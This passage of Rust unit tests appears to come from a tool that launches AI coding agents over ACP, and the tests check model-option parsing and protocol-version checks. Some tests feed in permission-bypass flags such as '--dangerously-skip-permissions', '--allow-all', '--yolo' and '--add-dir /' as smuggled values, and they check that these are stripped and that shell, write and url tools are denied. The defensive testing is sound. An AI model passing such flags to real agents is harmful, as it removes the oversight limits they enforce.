                    { "modelId": "gemini-pro", "name": "Gemini Pro" }
                ]
            }
        }));
        assert_eq!(
            models,
            vec![
                PanelModelOption {
                    id: "gemini-flash".to_owned(),
                    label: "Gemini Flash".to_owned(),
                    is_default: false,
                },
                PanelModelOption {
                    id: "gemini-pro".to_owned(),
                    label: "Gemini Pro".to_owned(),
                    is_default: true,
                },
            ]
        );

        let from_config = parse_acp_models(&json!({
            "configOptions": [{
                "id": "model",
                "category": "model",
                "currentValue": "claude-opus",
                "options": [
                    { "value": "claude-sonnet", "name": "Claude Sonnet" },
                    { "value": "claude-opus", "name": "Claude Opus" }
                ]
            }]
        }));
        assert_eq!(
            from_config,
            vec![
                PanelModelOption {
                    id: "claude-sonnet".to_owned(),
                    label: "Claude Sonnet".to_owned(),
                    is_default: false,
                },
                PanelModelOption {
                    id: "claude-opus".to_owned(),
                    label: "Claude Opus".to_owned(),
                    is_default: true,
                },
            ]
        );
        assert_eq!(
            normalized_model_override(Some("--dangerously-skip-permissions")),
            None
        );
        assert_eq!(normalized_model_override(Some("opus")), Some("opus"));
    }

    #[test]
    fn the_model_option_counts_before_the_older_models_field() {
        let models = json!({
            "currentModelId": "old",
            "availableModels": [{ "modelId": "old", "name": "Old" }]
        });
        let option = json!([{
            "id": "model",
            "category": "model",
            "currentValue": "new",
            "options": [{ "value": "new", "name": "New" }]
        }]);
        for (answer, expected) in [
            (json!({ "models": models, "configOptions": option }), "new"),
            (json!({ "models": models, "configOptions": [] }), "old"),
            (json!({ "models": models }), "old"),
        ] {
            let listed = parse_acp_models(&answer);
            assert_eq!(listed.len(), 1, "{answer}");
            assert_eq!(
                (listed[0].id.as_str(), listed[0].is_default),
                (expected, true)
            );
            assert_eq!(current_session_model(&answer), Some(expected));
        }
    }

    #[test]
    fn grouped_model_options_are_listed_in_order() {
        let grouped = parse_acp_models(&json!({
            "configOptions": [{
                "id": "model",
                "category": "model",
                "currentValue": "opus",
                "options": [
                    { "group": "anthropic", "name": "Anthropic", "options": [
                        { "value": "sonnet", "name": "Sonnet" },
                        { "value": "opus", "name": "Opus" }
                    ]},
                    { "value": "flat", "name": "Flat" },
                    { "group": "google", "name": "Google", "options": [
                        { "value": "gemini", "name": "Gemini" }
                    ]}
                ]
            }]
        }));
        let ids: Vec<(&str, bool)> = grouped
            .iter()
            .map(|model| (model.id.as_str(), model.is_default))
            .collect();
        assert_eq!(
            ids,
            [
                ("sonnet", false),
                ("opus", true),
                ("flat", false),
                ("gemini", false)
            ]
        );
    }

    #[test]
    fn only_acp_v1_is_accepted_at_initialization() {
        assert!(check_protocol_version(&json!({ "protocolVersion": 1 })).is_ok());
        let error = check_protocol_version(&json!({})).unwrap_err();
        assert!(error.contains("did not name"), "{error}");
        assert!(check_protocol_version(&json!({ "protocolVersion": null })).is_err());
        let error = check_protocol_version(&json!({ "protocolVersion": 2 })).unwrap_err();
        assert!(error.contains("version 2"), "{error}");
        assert!(check_protocol_version(&json!({ "protocolVersion": "1" })).is_err());
    }

    #[test]
    fn copilot_preset_upgrades_to_hardened_acp_invocation_and_replaces_model() {
        let mut profile = AgentProfile::copilot_host();
        profile.command = "copilot -p {prompt} --effort --allow-all --effort=-x --model= --yolo --add-dir / --model gpt-4.1 --reasoning-effort=high --output-format json --session-id {session_id}".to_owned();
        let config = PanelSessionConfig {
            profile,
            working_dir: "~/.rusty-teams/answer".to_owned(),
            system_prompt: String::new(),
            resume_session_id: None,
            model_override: Some("claude-sonnet-4.6".to_owned()),
            mcp: None,
            mcp_config_directory: None,
        };
        let invocation = build_acp_invocation(&config, "/work").unwrap();
        assert_eq!(invocation.program, "copilot");
        assert!(invocation.args.starts_with(&[
            "--acp".to_owned(),
            "--stdio".to_owned(),
            "--disable-builtin-mcps".to_owned(),
            "--deny-tool=write".to_owned(),
            "--deny-tool=shell".to_owned(),
            "--deny-tool=url".to_owned(),
        ]));
        assert!(
            invocation
                .args
                .contains(&"--reasoning-effort=high".to_owned())
        );
        assert!(
            invocation
                .args
                .windows(2)
                .any(|pair| pair == ["--model", "claude-sonnet-4.6"])
        );
        for forbidden in [
            "-p",
            "--effort",
            "--effort=-x",
            "--model=",
            "--allow-all",
            "--yolo",
            "--add-dir",
            "gpt-4.1",
            "--output-format",
            "--session-id",
        ] {
            assert!(
                !invocation.args.iter().any(|arg| arg == forbidden),
                "must strip {forbidden}"
            );
        }
    }
}
